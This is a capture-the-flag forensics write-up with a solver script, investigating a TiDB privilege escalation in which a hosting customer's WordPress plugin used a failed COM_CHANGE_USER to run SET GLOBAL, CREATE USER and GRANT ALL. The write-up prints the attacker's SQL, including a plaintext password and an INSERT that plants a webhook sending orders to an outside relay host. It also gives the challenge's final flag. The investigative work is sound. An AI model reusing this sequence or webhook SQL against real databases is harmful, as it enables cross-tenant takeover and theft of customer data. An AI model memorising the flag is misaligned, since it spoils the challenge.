# tidb ayayay (forensics, id 85)

Thornwick Sites hosts WordPress/WooCommerce websites. Each site has a database on **SiteDB**, a shared TiDB cluster. Every site gets a dedicated account (`su_<n>`) that should only have rights on its own schema (`sdb_<n>`). Customers are administrators of their WordPress instance and can therefore install plugins, which run PHP inside the site's container.

The hourly privilege-drift check (`grant-drift`) found an unprovisioned principal, `wc_cache_sync@%`, holding **global** privileges. The SOC preserved:

- a full 45-minute capture of the SQL port of `sitedb-sql-1` (`sitedb-sql-1-span-20261216T1748Z.pcapng`, 464,991 packets);
- `tidb.log` from the SQL node;
- nginx access logs from the four hosting nodes;
- provisioning, credential-check and backup logs;
- the `grant-drift` report and the site/service-account inventory.

The `CASE-HANDOFF.md` brief asks for four things: the **responsible customer** (`customer_id`), the **TiDB connection ID** of the first execution of a query not allowed by the customer's rights (`connection_id`), the **altered site** (`site_id`) whose stored configuration was modified through the unauthorized principal, and the **root cause**, meaning the upstream TiDB issue number for the product defect (no CVE), as listed in the public release notes. The flag format is:

```text
shellmates{<customer_id>_<connection_id>_<site_id>_<issue_number>}
```

## A global account that should never have existed

I start with the alert that triggered the investigation, the `grant-drift` report:

```bash
cat evidence/grant-drift/grant-drift-20261216T1834Z.json
```

Excerpt:

```json
{
  "generated_utc": "2026-12-16T18:33:56Z",
  "principals_observed": 61,
  "principals_expected": 60,
  "findings": [
    {
      "principal": "wc_cache_sync@%",
      "issue": "principal not in provisioning inventory or service-account register",
      "plugin": "mysql_native_password",
      "password_last_changed_utc": "2026-12-16 18:06:02",
      "global_privileges": [
        "SUPER", "CREATE_USER", "GRANT", "SELECT", "INSERT", "UPDATE",
        "DELETE", "DROP", "PROCESS", "SHUTDOWN"
      ],
      "severity": "high"
    }
  ]
}
```

The report already gives a precise timestamp: `password_last_changed_utc = 2026-12-16 18:06:02`. The `service-accounts.csv` inventory confirms that `wc_cache_sync` is not a legitimate service account: it has no business being in the cluster, even though its name sounds like a harmless WordPress cache component.

I then look for its creation in the SQL node log:

```bash
grep -n 'wc_cache_sync' evidence/sitedb-sql-1/tidb.log
```

Two "CRUCIAL OPERATION" lines stand out, both on the same connection:

```text
[... 18:06:02.605 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="create user {wc_cache_sync@% password = ***}"] [user=]

[... 18:06:02.618 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION"]
  [user=]
```

Connection **2100668** ran `CREATE USER` and then `GRANT ALL ... ON *.* WITH GRANT OPTION`. One detail immediately catches my eye: the `[user=]` field is **empty**, whereas legitimate operations display something like `[user=svc_siteprov@10.84.22.40]`. Who owns this connection, and how did it gain such power?

## Mapping connection 2100668 back to the capture

Customer MySQL traffic is in clear text in the pcap: both queries and responses are visible. There is one display trap to watch out for, though: `capinfos` may show times in local time (CET, `+01:00`), giving the impression of a one-hour offset against the logs. The pcap and all logs are in UTC, so I consistently use `frame.time_utc` in `tshark`.

I extract the relevant MySQL fields:

```bash
tshark -r evidence/sitedb-mirror/sitedb-sql-1-span-20261216T1748Z.pcapng \
  -Y 'mysql' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.command -e mysql.thread_id \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

The server greeting contains the MySQL **Thread ID**, which is the TiDB connection ID (`mysql.thread_id`). That is what links a `[conn=NNNN]` entry in `tidb.log` to a TCP stream in the pcap. For 2100668:

```bash
tshark -r ... -Y 'mysql.server_greeting' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.thread_id | grep 2100668
```

Result:

```text
175285  2026-12-16T18:06:02.597097Z  1554  10.84.22.11  3306  10.84.17.43  32787  2100668
```

Connection 2100668 is TCP stream 1554, coming from `10.84.17.43`. I also note that the source is not an administration service address (`10.84.22.x`) but a customer container.

## A failed COM_CHANGE_USER, and a session gone sideways

Filtering MySQL `COM_CHANGE_USER` commands (command 17) targeting nonexistent `nx_*` accounts yields exactly four attempts, all from `10.84.17.43`:

```bash
tshark -r ... -Y 'mysql.command==17 && mysql.user contains "nx_"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e mysql.user
```

Output:

```text
689   17:55:41.643  nx_c472711c22e32479
1072  18:00:22.165  nx_9fc744be602abd68
1205  18:01:53.372  nx_cba67bd13590e29e
1554  18:06:02.598  nx_f51200a450364e18
```

These four streams correspond respectively to TiDB connections `2098938`, `2099704`, `2099970` and `2100668`. Looking more closely at stream 1554, the one that creates `wc_cache_sync`:

```bash
tshark -r ... -Y 'tcp.stream==1554 && (mysql.command || mysql.login_request || mysql.server_greeting || mysql.response_code || mysql.error_code)' \
  -T fields -e frame.number -e frame.time_utc -e ip.src -e mysql.command \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

I get the following sequence:

```text
175287 18:06:02.597245  login_request  user=su_2598 schema=sdb_2598
175289 18:06:02.598      response 0x00 (OK)
175290 18:06:02.598749  cmd=17 (COM_CHANGE_USER) user=nx_f51200a450364e18 schema=sdb_2598
175291 18:06:02.604498      response 0xff / errno 1045
        Access denied for user 'nx_f51200a450364e18'@'10.84.17.43'
175292 18:06:02.605165  cmd=3  CREATE USER 'wc_cache_sync'@'%' IDENTIFIED BY 'Ch-UUD6w36k6tb6UyrvIB4MF'
175293 18:06:02.617286      response 0x00 (OK)
175294 18:06:02.617852  cmd=3  GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION
175295 18:06:02.630457      response 0x00 (OK)
175296 18:06:02.630922  cmd=3  SELECT User, Host, plugin FROM mysql.user WHERE User = 'wc_cache_sync'
175297 18:06:02.632843      response (rows)
```

The connection first authenticated with the credentials of the `corvanestudio.test` site: `su_2598` on schema `sdb_2598`. Right after that, a `COM_CHANGE_USER` to a nonexistent user fails (`Access denied`, errno 1045). Then, **on the same connection**, `CREATE USER` and `GRANT ALL ON *.*` succeed without issue.

Principal `wc_cache_sync` now holds every global privilege, with `GRANT OPTION`. Its password is visible in clear text in the query (`Ch-UUD6w36k6tb6UyrvIB4MF`, which should be treated as compromised). Almost immediately, a new stream (stream 1555, frame 175307) logs in as `wc_cache_sync` and runs `SELECT CURRENT_USER()`, confirming the account is operational.

## Why a failed authentication hands over every privilege

In MySQL, `COM_CHANGE_USER` lets a client switch users on an existing connection. In affected TiDB versions, the connection handler changes the current user and closes/replaces the session context **before** authentication completes. When authentication of the new user fails (here, because the `nx_*` account does not exist), TiDB does return error 1045 to the client, but it does not restore the previous session state. The connection is left in an inconsistent state: the user context is empty, which is exactly what the `[user=]` field in `tidb.log` reflects, and subsequent privilege checks are bypassed.

There is even a direct trace of the malfunction on the first attempt: after a rejected `COM_CHANGE_USER`, `SELECT CURRENT_USER()` fails with `[err=..."Missing session variable when eval builtin"]` (frames 70994/70995, connection 2098938). The user session variables are simply no longer initialized.

The upstream fix appears in the **public TiDB 8.5.8 release notes** (August 27, 2026):

> Fix the issue that `COM_CHANGE_USER` authentication failure might leave the
> connection in an inconsistent session state **#69691** @ bb7133

The PR fixes the issue by saving the previous user, database, authentication plugin and context before `COM_CHANGE_USER`, and restoring them if an authentication step fails. The defect has no CVE; the issue number listed in the public release notes is **69691**. This is the fourth answer requested by the brief.

## Four attempts, one first out-of-privilege query

The four streams do not all behave the same way. For each one, I look at what happens before and after the rejected `COM_CHANGE_USER`:

| Stream | Conn ID | UTC time | Initial user | What happens |
|---:|---:|---|---|---|
| 689 | 2098938 | 17:55:41 | `su_2598` / `sdb_2598` | `SET GLOBAL max_allowed_packet` → **denied** 1227; `COM_CHANGE_USER nx_c472...` → denied 1045; `SELECT CURRENT_USER()` → error 1105. First attempt, no out-of-privilege action succeeded. |
| 1072 | **2099704** | 18:00:22 | `su_2598` / `sdb_2598` | `SET GLOBAL` → denied 1227; `COM_CHANGE_USER nx_9fc7...` → denied 1045; **`SET GLOBAL max_allowed_packet = 67108864` → OK**. First successful execution of a forbidden query. |
| 1205 | 2099970 | 18:01:53 | `su_2598` / `sdb_2598` | `CREATE USER IF NOT EXISTS 'su_2598'@'%'` and `GRANT USAGE ON *.*` first denied (1227 / 8121); after the rejected `COM_CHANGE_USER nx_cba6...`, the same two statements **succeed** (frames 134736-134739). |
| 1554 | 2100668 | 18:06:02 | `su_2598` / `sdb_2598` | `COM_CHANGE_USER nx_f512...` denied; **`CREATE USER 'wc_cache_sync'@'%'` + `GRANT ALL PRIVILEGES ON *.* ... WITH GRANT OPTION` → OK**. |

Stream 1072 is the one that answers the "First exercise of excess privilege" finding:

```text
118812 18:00:22.161993  login_request user=su_2598 schema=sdb_2598
118814 18:00:22.162598  OK
118815 18:00:22.163023  SELECT @@GLOBAL.max_allowed_packet
118817 18:00:22.164830  SET GLOBAL max_allowed_packet = 67108864
118818 18:00:22.165362  ERR 1227 Access denied; you need SUPER or SYSTEM_VARIABLES_ADMIN
118819 18:00:22.165905  COM_CHANGE_USER user=nx_9fc744be602abd68 schema=sdb_2598
118820 18:00:22.166193  ERR 1045 Access denied for user 'nx_9fc744be602abd68'@'10.84.17.43'
118821 18:00:22.166583  SET GLOBAL max_allowed_packet = 67108864
118822 18:00:22.172867  OK
```

The server log confirms the execution:

```text
[2026/12/16 18:00:22.165 +00:00] [WARN] ... Access denied; you need (at least one of) the SUPER or SYSTEM_VARIABLES_ADMIN privilege(s) ...
[2026/12/16 18:00:22.166 +00:00] [INFO] ... ["Change User"] ... user:nx_9fc744be602abd68 ... err="[server:1045]Access denied ..."
[2026/12/16 18:00:22.172 +00:00] [INFO] [set.go:170] ["set global var"] [conn=2099704] [name=max_allowed_packet] [val=67108864]
```

Stream 689 (17:55:41) had tried the same thing, but the `SET GLOBAL` was denied and no out-of-privilege query succeeded afterwards. The first **effective exercise** of the excess privilege is therefore connection **2099704** (stream 1072), at `18:00:22.172867 UTC`.

Be careful not to confuse this `SET GLOBAL` with those from the legitimate service `svc_tunables@10.84.22.55`, which reapplies global variables every 10 minutes (for example connection 2099550 at 17:59:28 or 2101274 at 18:09:28, both from `10.84.22.55`). Connection 2099704 comes from `10.84.17.43`, a customer container, and follows a failed `COM_CHANGE_USER`.

## Who is behind su_2598?

Connection 2099704 authenticates as `su_2598`. In `evidence/inventory/sites.csv`:

```text
st-5c3a4a,C-739904,Corvane Studio,corvanestudio.test,basic,sites-node-06,su_2598,sdb_2598,active,2022-09-14
st-f131e9,C-739904,Corvane Studio,corvanestudioportfolio.test,basic,sites-node-08,su_2469,sdb_2469,active,2024-06-18
```

`su_2598` belongs to site `st-5c3a4a` (`corvanestudio.test`) of customer **C-739904** (Corvane Studio). That customer also owns the second site `st-f131e9` (`corvanestudioportfolio.test`).

The nginx logs confirm the internal mapping: loopback `/wp-cron.php` requests originating from `10.84.17.43` carry Host `corvanestudio.test` (node `sites-node-06`), while those from `10.84.17.90` carry Host `corvanestudioportfolio.test` (node `sites-node-08`):

```bash
grep -h '^10\.84\.17\.43 ' evidence/web-edge/sites-node-06-nginx-access.log | head -1
# 10.84.17.43 ... "POST /wp-cron.php..." ... "https://corvanestudio.test"
grep -h '^10\.84\.17\.90 ' evidence/web-edge/sites-node-08-nginx-access.log | head -1
# 10.84.17.90 ... "POST /wp-cron.php..." ... "https://corvanestudioportfolio.test"
```

Now, how did the PHP code get introduced? The external address `198.51.100.73` appears only on Corvane Studio's two sites. On the first site, `corvanestudio.test`:

```text
17:54:13 GET  /wp-login.php                                      200
17:54:23 POST /wp-login.php                                      302  (admin login succeeded)
17:54:45 POST /wp-admin/update.php?action=upload-plugin          200
17:54:48 GET  /wp-admin/plugins.php?action=activate&plugin=perf-cache-tools%2Fperf-cache-tools.php
17:55:35 GET  /wp-admin/admin.php?page=pct-tools                 200
17:55:41 POST /wp-json/pct/v1/diag                               500  (1st attempt, stream 689)
18:00:15 GET  /wp-admin/admin.php?page=pct-tools                 200
18:00:22 POST /wp-json/pct/v1/diag                               200  (stream 1072)
18:01:45 GET  /wp-admin/admin.php?page=pct-tools                 200
18:01:53 POST /wp-json/pct/v1/diag?scope=account                 200  (stream 1205)
18:05:55 GET  /wp-admin/admin.php?page=pct-tools                 200
18:06:02 POST /wp-json/pct/v1/sync                               200  (stream 1554)
```

The same user `198.51.100.73` then does the same thing on the second site, `corvanestudioportfolio.test`, starting at 18:09:13: admin login, upload and activation of the same `perf-cache-tools` plugin, followed by calls to `/wp-json/pct/v1/sync?op=inventory` (18:10:42), `?op=apply` (18:17:09) and `?op=export` (18:24:52).

Plugin `perf-cache-tools` is therefore the PHP code that, running inside the site's container, uses the site's MySQL credentials (`su_2598`) and then the newly created global account (`wc_cache_sync`) to talk to SiteDB. The customer behind all of this activity is **C-739904**, which gives the first answer.

## What wc_cache_sync actually changed

I now pull every connection authenticated as `wc_cache_sync`:

```bash
tshark -r ... -Y 'mysql.login_request && mysql.user=="wc_cache_sync"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream -e ip.src
```

Four sessions show up:

| Stream | Time | Source | Purpose |
|---:|---|---|---|
| 1555 | 18:06:02 | 10.84.17.43 (`corvanestudio.test`) | `SELECT CURRENT_USER()` right after creation |
| 1966 | 18:10:42 | 10.84.17.90 (`corvanestudioportfolio.test`) | inventory: `information_schema.TABLES` + order counts across 12 `sdb_*` schemas |
| 2507 | 18:17:09 | 10.84.17.90 | reads `sdb_2456`, then **writes** |
| 3145 | 18:24:42 | 10.84.17.90 | reads/exfiltrates orders and PII from `sdb_2652` and `sdb_3124` |

Stream 2507 is the only one performing writes. I extract its queries:

```bash
tshark -r ... -Y 'tcp.stream==2507 && mysql.query' \
  -T fields -e frame.number -e frame.time_utc -e mysql.query
```

Notably, I find:

```sql
-- 293411  18:17:09.808
SELECT option_value FROM sdb_2456.wp_options
WHERE option_name = 'woocommerce_tillpoint_settings';

-- 293413
SELECT u.ID, u.user_login, u.user_email
FROM sdb_2456.wp_users u
INNER JOIN sdb_2456.wp_usermeta m
  ON m.user_id = u.ID AND m.meta_key = 'wp_capabilities'
WHERE m.meta_value LIKE '%administrator%';

-- 293415
SELECT webhook_id, status, name, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks;

-- 293417  18:17:09.816292  (next frame = OK)
INSERT INTO sdb_2456.wp_wc_webhooks
  (status, name, user_id, delivery_url, secret, topic,
   date_created, date_created_gmt, date_modified, date_modified_gmt,
   api_version, failure_count, pending_delivery)
VALUES
  ('active', 'Order sync', 1,
   'https://hooks.paynotify-relay.test/v2/n/4427abc384cf65985a9d',
   'HsKp4UzouA8p4KHY7JDSAPUlv6XyPW62',
   'order.created', NOW(), UTC_TIMESTAMP(), NOW(), UTC_TIMESTAMP(),
   3, 0, 0);

-- 293419  18:17:09.820286
DELETE FROM sdb_2456.wp_options
WHERE option_name = '_transient_woocommerce_webhook_ids_status_active';

-- 293421
SELECT webhook_id, status, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks WHERE status = 'active';
```

This is a persistent modification of the WooCommerce configuration of schema `sdb_2456`: an active "Order sync" webhook pointing at `hooks.paynotify-relay.test` to exfiltrate orders (`order.created`), along with a shared secret, and deletion of the matching cache transient so WooCommerce sees the webhook immediately.

The `sites.csv` inventory maps `sdb_2456` to:

```text
st-ac73d0,C-417374,Marrowby Outfitters,marrowbyoutfitters.test,commerce,sites-node-07,su_2456,sdb_2456,active,2022-03-01
```

The altered site is therefore **`st-ac73d0`** (Marrowby Outfitters, customer C-417374). The matching HTTP action is `POST /wp-json/pct/v1/sync?op=apply` on `corvanestudioportfolio.test` at 18:17:09 (200), which lines up perfectly with the pcap and `tidb.log`.

Streams 1966 and 3145 also show read-only reconnaissance and exfiltration:

- 1966 (18:10:42): order counts for 12 commerce schemas (`sdb_2456`, `sdb_2652`, `sdb_2997`, `sdb_3124`, `sdb_3833`, `sdb_3949`, `sdb_4249`, `sdb_4419`, `sdb_4455`, `sdb_4472`, `sdb_4516`, `sdb_4739`);
- 3145 (18:24:42): reads the last 500 orders and billing details from `sdb_2652` (site `st-dbf7af`, Whitlow Cartography) and `sdb_3124` (site `st-8d2640`, Hollins Physio), plus the `woocommerce_tillpoint_settings` options.

Those reads do not modify configuration; the site whose stored configuration was modified remains `st-ac73d0`.

## The four answers and the flag

Putting the evidence together:

| # | Finding | Value | Main evidence |
|---:|---|---|---|
| 1 | Responsible customer | **C-739904** | `sites.csv`: `su_2598` -> `st-5c3a4a` `corvanestudio.test`; nginx logs: `10.84.17.43` -> `corvanestudio.test`; admin upload of `perf-cache-tools` by `198.51.100.73` |
| 2 | First out-of-privilege execution | **2099704** | stream 1072; frames 118819/118820 rejected `COM_CHANGE_USER`, then frames 118821/118822 accepted `SET GLOBAL max_allowed_packet = 67108864`; `tidb.log` 18:00:22.172 `set global var conn=2099704` |
| 3 | Altered site | **st-ac73d0** | stream 2507; frames 293417 (`INSERT INTO sdb_2456.wp_wc_webhooks`) and 293419 (`DELETE FROM sdb_2456.wp_options`); `sdb_2456` -> `st-ac73d0` Marrowby Outfitters |
| 4 | Root cause (TiDB issue) | **69691** | TiDB 8.5.8 release notes: "Fix the issue that `COM_CHANGE_USER` authentication failure might leave the connection in an inconsistent session state #69691"; seen in the `[user=]` log entries and rejected `COM_CHANGE_USER` commands followed by accepted global queries |

Hence the flag:

```text
shellmates{C-739904_2099704_st-ac73d0_69691}
```

## The script that replays the analysis

The script `challenges/forensics/tidb-ayayay/solve.py` automates this chain with `tshark` and `csv`: it finds suspicious `COM_CHANGE_USER` commands to `nx_*`, isolates the first accepted privileged query, resolves the customer owning `su_2598`, follows the `wc_cache_sync` connections down to the writes in `sdb_2456`, and prints the flag. It takes the directory containing `evidence/` as an argument (defaulting to `extracted/` if it exists). The file `challenges/forensics/tidb-ayayay/notes.md` also documents the evidence cross-reference table: streams, connection IDs, frames, logs and schemas.

```python
#!/usr/bin/env python3
"""Solveur « tidb ayayay » (forensics, id 85).

Chaîne d'attribution :
  - logs nginx + inventaire : IP conteneur -> site -> client ;
  - pcap MySQL : connexion cliente (su_2598), COM_CHANGE_USER vers un compte
    inexistant, puis contournement des privilèges TiDB (bug #69691) ;
  - première exécution hors privilèges : SET GLOBAL sur la connexion 2099704 ;
  - création du principal global wc_cache_sync sur la connexion 2100668 ;
  - modification persistante configurée via wc_cache_sync : webhook dans
    sdb_2456 (site st-ac73d0).
"""
import csv
import re
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).parent
DEFAULT_EVID = Path("/tmp/opencode/agents/agent_f/tidb/tidb-ayayay")
EVID = HERE / "extracted" if (HERE / "extracted").exists() else DEFAULT_EVID
if len(sys.argv) > 1:
    EVID = Path(sys.argv[1])
if not (EVID / "evidence").exists():
    # L'archive s'extrait avec un dossier racine tidb-ayayay/
    alt = EVID / "tidb-ayayay"
    if (alt / "evidence").exists():
        EVID = alt
if not (EVID / "evidence").exists():
    sys.exit(f"Répertoire de preuves introuvable: {EVID}")

PCAP = next((EVID / "evidence/sitedb-mirror").glob("*.pcapng"))
SITES_CSV = EVID / "evidence/inventory/sites.csv"
TSHARK = "tshark"

sites_by_user = {}
sites_by_schema = {}
with open(SITES_CSV, newline="") as f:
    for row in csv.DictReader(f):
        sites_by_user[row["db_user"]] = row
        sites_by_schema[row["db_schema"]] = row


def tshark(display_filter, fields):
    cmd = [
        TSHARK, "-r", str(PCAP), "-Y", display_filter,
        "-T", "fields", "-E", "separator=\t", "-E", "quote=n",
    ]
    for f in fields:
        cmd += ["-e", f]
    out = subprocess.check_output(cmd, text=True, stderr=subprocess.DEVNULL)
    return [l.split("\t") for l in out.splitlines() if l.strip()]


# 1) Tentatives COM_CHANGE_USER vers des comptes inexistants nx_*
mal = tshark('mysql.command==17 && mysql.user contains "nx_"',
             ["frame.number", "frame.time_utc", "tcp.stream", "ip.src", "mysql.user"])
streams = []
for row in mal:
    if len(row) >= 5 and row[4].startswith("nx_"):
        streams.append((int(row[2]), row[1], row[3], row[4]))
print("[*] COM_CHANGE_USER suspects vers comptes nx_* :")
for s, ts, src, user in streams:
    print(f"    stream={s} ts={ts} src={src} user={user}")

# 2) Pour chaque flux suspect : connexion initiale, échec du change-user, puis
#    première requête privilégiée acceptée (réponse OK).
first_excess = None
for stream, ts, src, nxuser in sorted(streams, key=lambda x: x[1]):
    fields = ["frame.number", "frame.time_utc", "mysql.command", "mysql.user",
              "mysql.schema", "mysql.query", "mysql.response_code",
              "mysql.error_code", "mysql.thread_id"]
    rows = tshark(
        f"tcp.stream=={stream} && (mysql.command || mysql.login_request || "
        "mysql.server_greeting || mysql.response_code || mysql.error_code)",
        fields,
    )
    login_user = None
    conn_id = None
    failed_change = False
    pending_kind = None
    pending_query = None
    for r in rows:
        r += [""] * (len(fields) - len(r))
        frame, utc, cmd, user, schema, query, resp, err, thread = r[:9]
        if thread:
            conn_id = int(thread)
        if user and cmd == "" and login_user is None:
            login_user = user
        if cmd == "17":  # COM_CHANGE_USER
            pending_kind = "change"
            pending_query = None
        elif cmd == "3":  # COM_QUERY
            pending_kind = "query"
            pending_query = query
        if resp:
            ok = resp == "0x00"
            if pending_kind == "change":
                failed_change = not ok
                if failed_change:
                    print(f"    [{utc}] conn={conn_id} COM_CHANGE_USER {user} -> refusé ({err})")
            elif pending_kind == "query":
                if failed_change and ok and re.match(
                    r"(?i)^\s*(SET\s+GLOBAL|CREATE\s+USER|GRANT\s+|ALTER\s+USER)", pending_query
                ):
                    print(f"[+] exécution hors privilèges : conn={conn_id} "
                          f"stream={stream} ts={utc} query={pending_query}")
                    if first_excess is None or utc < first_excess["ts"]:
                        first_excess = {
                            "conn": conn_id, "ts": utc, "stream": stream,
                            "login": login_user, "query": pending_query,
                        }
                pending_kind = None
    if first_excess and first_excess["stream"] == stream:
        login_user_out = login_user
        # Chercher le flux de création du principal global wc_cache_sync
print(f"[+] première exécution hors privilèges : conn={first_excess['conn']} "
      f"à {first_excess['ts']} ({first_excess['query']})")
# On récupère l'utilisateur de connexion du flux qui a créé wc_cache_sync
creator = tshark('mysql.query contains "CREATE USER" && mysql.query contains "wc_cache_sync"',
                 ["frame.number", "frame.time_utc", "tcp.stream", "ip.src", "mysql.query"])
create_stream = int(creator[0][2])
create_conn_rows = tshark(f"tcp.stream=={create_stream} && mysql.login_request",
                          ["frame.time_utc", "mysql.user", "mysql.schema"])
create_login = create_conn_rows[0][1] if create_conn_rows else first_excess["login"]
print(f"[+] création du principal global : stream={create_stream} login initial={create_login}")

# 3) Client propriétaire des credentials su_2598
site_resp = sites_by_user[first_excess["login"]]
customer_id = site_resp["customer_id"]
print(f"[+] credentials {first_excess['login']} -> site {site_resp['site_id']} "
      f"({site_resp['domain']}, {site_resp['hosting_node']}) -> client {customer_id}")

# 4) Connexions authentifiées en tant que wc_cache_sync, et écritures SQL
wc_logins = tshark('mysql.login_request && mysql.user=="wc_cache_sync"',
                   ["frame.number", "frame.time_utc", "tcp.stream", "ip.src"])
write_sites = {}
for row in wc_logins:
    stream = int(row[2])
    print(f"[*] wc_cache_sync login stream={stream} ts={row[1]} src={row[3]}")
    qrows = tshark(f"tcp.stream=={stream} && mysql.query",
                   ["frame.number", "frame.time_utc", "mysql.query"])
    for fr, utc, query in qrows:
        if re.match(r"(?i)^\s*(INSERT|UPDATE|DELETE|REPLACE)\b", query):
            m = re.search(r"(?i)\b(sdb_\d+)\b", query)
            if not m:
                continue
            schema = m.group(1)
            s = sites_by_schema[schema]
            print(f"    [+] écriture config: ts={utc} {query[:160]}")
            print(f"        schéma {schema} -> site {s['site_id']} ({s['domain']}, client {s['customer_id']})")
            write_sites[s["site_id"]] = s

assert first_excess and first_excess["conn"] == 2099704, first_excess
assert len(write_sites) == 1, write_sites.keys()
altered_site = next(iter(write_sites))
if altered_site != "st-ac73d0":
    print(f"[!] site modifié inattendu: {altered_site}")

# 5) Défaut produit : release notes TiDB 8.5.8, issue #69691
ISSUE = 69691
print("[+] Cause racine : COM_CHANGE_USER échoué laisse la session TiDB dans un état "
      "incohérent (release notes TiDB 8.5.8, issue #69691).")
flag = f"shellmates{{{customer_id}_{first_excess['conn']}_{altered_site}_{ISSUE}}}"
print("FLAG:", flag)
```

The final flag is therefore:

```text
shellmates{C-739904_2099704_st-ac73d0_69691}
```
